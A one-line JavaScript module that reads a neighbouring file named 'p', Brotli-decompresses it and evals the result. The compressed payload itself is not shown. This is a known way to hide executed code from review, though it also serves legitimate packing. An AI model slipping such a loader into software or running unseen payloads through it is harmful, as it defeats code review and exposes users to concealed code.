import f from'node:fs';import z from'node:zlib';eval(z.brotliDecompressSync(f.readFileSync(new URL('p',import.meta.url)))+'')
